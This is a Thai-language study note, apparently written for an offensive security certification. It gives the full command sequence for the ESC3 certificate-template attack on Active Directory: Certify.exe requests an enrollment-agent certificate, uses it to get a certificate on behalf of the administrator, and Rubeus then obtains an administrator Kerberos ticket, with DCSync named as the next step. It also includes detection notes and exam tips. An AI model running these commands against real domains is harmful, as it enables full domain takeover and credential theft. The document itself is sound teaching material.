## 🎯 อยู่ที่ขั้นตอนไหน (Attack Phase)

- Domain Privilege Escalation / Cross Trust Attacks

---

## 🔑 เงื่อนไขที่ต้องมี (Prerequisites)

- สิทธิ์ที่ต้องมี: Domain User ทั่วไป (ไม่ต้องเป็น Admin)
- เครื่องมือที่ต้องมี: Certify.exe, Rubeus.exe
- ข้อมูลที่ต้องรู้ล่วงหน้า:
    - ชื่อ CA Server
    - Template แรกที่มี EKU = Certificate Request Agent
    - Template สองที่ใช้ขอบัตรแทนคนอื่นได้

---

## ⚔️ คำสั่งโจมตี (Attack Command)

**ขั้นที่ 1 — หา Template ที่มีช่องโหว่**

```powershell
Certify.exe find /vulnerable
```

**ขั้นที่ 2 — ขอสิทธิ์เจ้าหน้าที่ก่อน**

```powershell
Certify.exe request /ca:mcorp-dc.moneycorp.local\moneycorp-MCORP-DC-CA /template:SmartCardEnrollment-Agent
```

→ ได้ **cert.pem** มาครับ

**ขั้นที่ 3 — แปลง .pem เป็น esc3agent.pfx**

```powershell
openssl pkcs12 -in cert.pem -keyex -CSP "Microsoft Enhanced Cryptographic Provider v1.0" -export -out esc3agent.pfx
```

→ ระหว่างรันจะถามตั้ง Password → ใส่ **SecretPass@123**  
→ ได้ **esc3agent.pfx** มาครับ

**ขั้นที่ 4 — ใช้สิทธิ์เจ้าหน้าที่ขอบัตรแทน Administrator**

```powershell
Certify.exe request /ca:mcorp-dc.moneycorp.local\moneycorp-MCORP-DC-CA /template:SmartCardEnrollment-Users /onbehalfof:dcorp\administrator /enrollcert:esc3agent.pfx /enrollcertpw:SecretPass@123
```

→ ได้ **cert.pem** อันใหม่มาครับ

**ขั้นที่ 5 — แปลง .pem เป็น esc3user-DA.pfx**

```powershell
openssl pkcs12 -in cert.pem -keyex -CSP "Microsoft Enhanced Cryptographic Provider v1.0" -export -out esc3user-DA.pfx
```

→ ระหว่างรันจะถามตั้ง Password → ใส่ **SecretPass@123**  
→ ได้ **esc3user-DA.pfx** มาครับ

**ขั้นที่ 6 — เอา Certificate ไปแลก Kerberos Ticket**

```powershell
Rubeus.exe asktgt /user:administrator /certificate:esc3user-DA.pfx /password:SecretPass@123 /ptt
```

→ ได้ TGT ของ Administrator เลยครับ

---

## ✅ ผลลัพธ์ที่ได้ (What You Get)

- ได้ Certificate สิทธิ์เจ้าหน้าที่ (Certificate Request Agent) มาก่อน
- ได้ Certificate ในชื่อ Administrator
- เข้าระบบในฐานะ Domain Admin หรือ Enterprise Admin ได้เลย

---

## ➡️ ขั้นต่อไป (Next Step / Attack Path)

- ใช้ TGT ที่ได้ไป [[DCSync]] เพื่อดึง Hash ทั้งหมด
- ใช้ Certificate ข้ามไปขอสิทธิ์ Enterprise Admin ใน Forest อื่น

---

## 🛡️ ร่องรอยที่ทิ้งไว้ (Detection Notes)

- มีการขอ Certificate จาก Template ที่มี EKU = Certificate Request Agent โดย User ทั่วไป
- มีการขอ Certificate แทนคนอื่น (onbehalfof) ที่ผิดปกติ

---

## 💡 จุดที่ต้องระวัง / คำถามที่ชอบออกสอบ

- ESC3 ต้องใช้ Template **2 อัน** เสมอ ต่างจาก ESC1 ที่ใช้แค่อันเดียว
- EKU = Certificate Request Agent คือหัวใจของการโจมตี ถ้าไม่มีสิทธิ์นี้ก่อน โจมตีต่อไม่ได้เลย
- ถึงแม้ Admin จะ Reset Password แล้ว Certificate ที่ได้มายังใช้งานได้อยู่

